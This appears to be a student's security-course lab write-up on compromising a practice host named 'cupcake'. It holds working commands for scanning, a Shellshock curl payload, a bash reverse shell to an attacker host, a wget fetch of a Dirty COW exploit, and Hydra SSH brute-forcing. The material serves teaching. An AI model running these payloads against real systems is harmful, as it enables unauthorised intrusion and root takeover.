# SEC-335 Week 4: Exploiting Cupcake

## Overview

This week's lab focused on performing an **end-to-end attack** on `cupcake.shire.org` at `10.0.5.23`. The exercise involved **reconnaissance, vulnerability scanning, remote code execution, password cracking, and privilege escalation** to achieve root access. 

Key tools and techniques covered:

- **Nmap** for network scanning and version detection
- **Nikto** for web vulnerability scanning
- **Gobuster** for directory enumeration
- **Metasploit** for automated exploitation
- **Hydra** for brute-force attacks
- **Python HTTP server** for file transfers
- **Privilege escalation techniques** using kernel exploits

---

## Part 1: Active Reconnaissance

We started by identifying open ports and running services on the target.

### Network Scanning with Nmap

```bash
nmap -sC -sV -T4 -p- 10.0.5.23
```

Findings:
- **Open Ports:** 22 (SSH), 80 (HTTP)
- **Web Server:** Apache 2.4.6
- **Operating System:** Likely CentOS 7

#### Web Enumeration

### Scanning with Nikto
```bash
nikto -h http://10.0.5.23
```
- Discovered **status.cgi** script
- Found potential **Shellshock vulnerability**

### Directory Enumeration with Gobuster
```bash
gobuster dir -u http://10.0.5.23 -w /usr/share/wordlists/dirb/common.txt
```
- Discovered `/cgi-bin/`

✅ **Deliverables:**
- Screenshot of `nmap` scan results
- Screenshot of `nikto` and `gobuster` outputs

![image](https://github.com/user-attachments/assets/148ca3cd-9557-4d7d-95d8-bf3605f336a7)

![image](https://github.com/user-attachments/assets/f4991042-23d5-462c-8e94-926106db607c)

---

## Part 2: Exploiting the Shellshock Vulnerability

Based on our reconnaissance, the Apache server running `status.cgi` appeared vulnerable to **Shellshock (CVE-2014-6271)**. We tested for vulnerability by running:

```bash
curl -A '() { :; }; echo; /bin/bash -c "echo vulnerable"' http://10.0.5.23/cgi-bin/status.cgi
```

Since the server responded with `vulnerable`, we exploited it to obtain system information:

```bash
curl -A '() { :; }; echo; /bin/bash -c "id"' http://10.0.5.23/cgi-bin/status.cgi
```

✅ **Deliverables:**
- Screenshot of successful Shellshock exploit

![image](https://github.com/user-attachments/assets/bde623a4-a920-4e58-8caf-4fdfd10398f9)

![image](https://github.com/user-attachments/assets/af485da1-2e34-47aa-aca8-20b137eaeee0)

![image](https://github.com/user-attachments/assets/6363ee00-36bd-4f19-8460-546fb78d6771)

![image](https://github.com/user-attachments/assets/52cc64be-d510-4b0b-beda-a06b5e1e36ed)

---

## Part 3: Gaining a Foothold

To obtain further system access, we created a **reverse shell** using Netcat.

### Reverse Shell Exploit

On our attacking machine:
```bash
nc -lvnp 4444
```

Executing the payload on the target:
```bash
curl -A '() { :; }; echo; /bin/bash -c "bash -i >& /dev/tcp/<attacker-ip>/4444 0>&1"' http://10.0.5.23/cgi-bin/status.cgi
```

---

## Part 4: Privilege Escalation

After gaining a foothold, we checked **kernel version** to identify possible privilege escalation exploits.

```bash
uname -r
```

### Searching for Exploits

We used `searchsploit` to find applicable privilege escalation exploits:
```bash
searchsploit Linux Kernel <version>
```

A **dirty cow exploit (CVE-2016-5195)** was available.

### Compiling and Running the Exploit

We transferred the exploit to the target using a **Python HTTP server**:

On our attack machine:
```bash
python3 -m http.server 8080
```

On the target:
```bash
wget http://<attacker-ip>:8080/exploit.c
```

After compiling and executing:
```bash
gcc exploit.c -o exploit
./exploit
```

We confirmed root access:
```bash
id
cat /root/root-flag.txt
```

✅ **Deliverables:**
- Screenshot showing `id` command output as root
- Screenshot of `root-flag.txt`

---

## Part 5: Brute Force SSH Login

Using **Hydra**, we brute-forced SSH credentials based on extracted usernames from `/etc/passwd`.

```bash
hydra -L userlist.txt -P rockyou.txt 10.0.5.23 ssh
```

After successful authentication, we logged into SSH:
```bash
ssh user@10.0.5.23
```

✅ **Deliverables:**
- Screenshot of Hydra session
- Screenshot of SSH login

---

## Reflection

This exercise simulated a real-world attack chain, covering **reconnaissance, exploitation, and privilege escalation**. Key takeaways:

- **Shellshock remains a critical vulnerability in outdated systems.**
- **Directory enumeration can uncover hidden attack vectors.**
- **Reverse shells provide deeper access for exploitation.**
- **Privilege escalation requires understanding Linux kernel vulnerabilities.**
- **Password brute-forcing is a viable entry method for weak authentication.**

Future research areas:
- Automating reconnaissance and enumeration.
- Alternative root privilege escalation methods.
- Defending against these types of attacks.

✅ **Final Deliverables:**
- **Full documentation of the attack steps.**
- **Screenshots of all key stages.**

---

This concludes the Week 4 lab on **Exploiting Cupcake**.
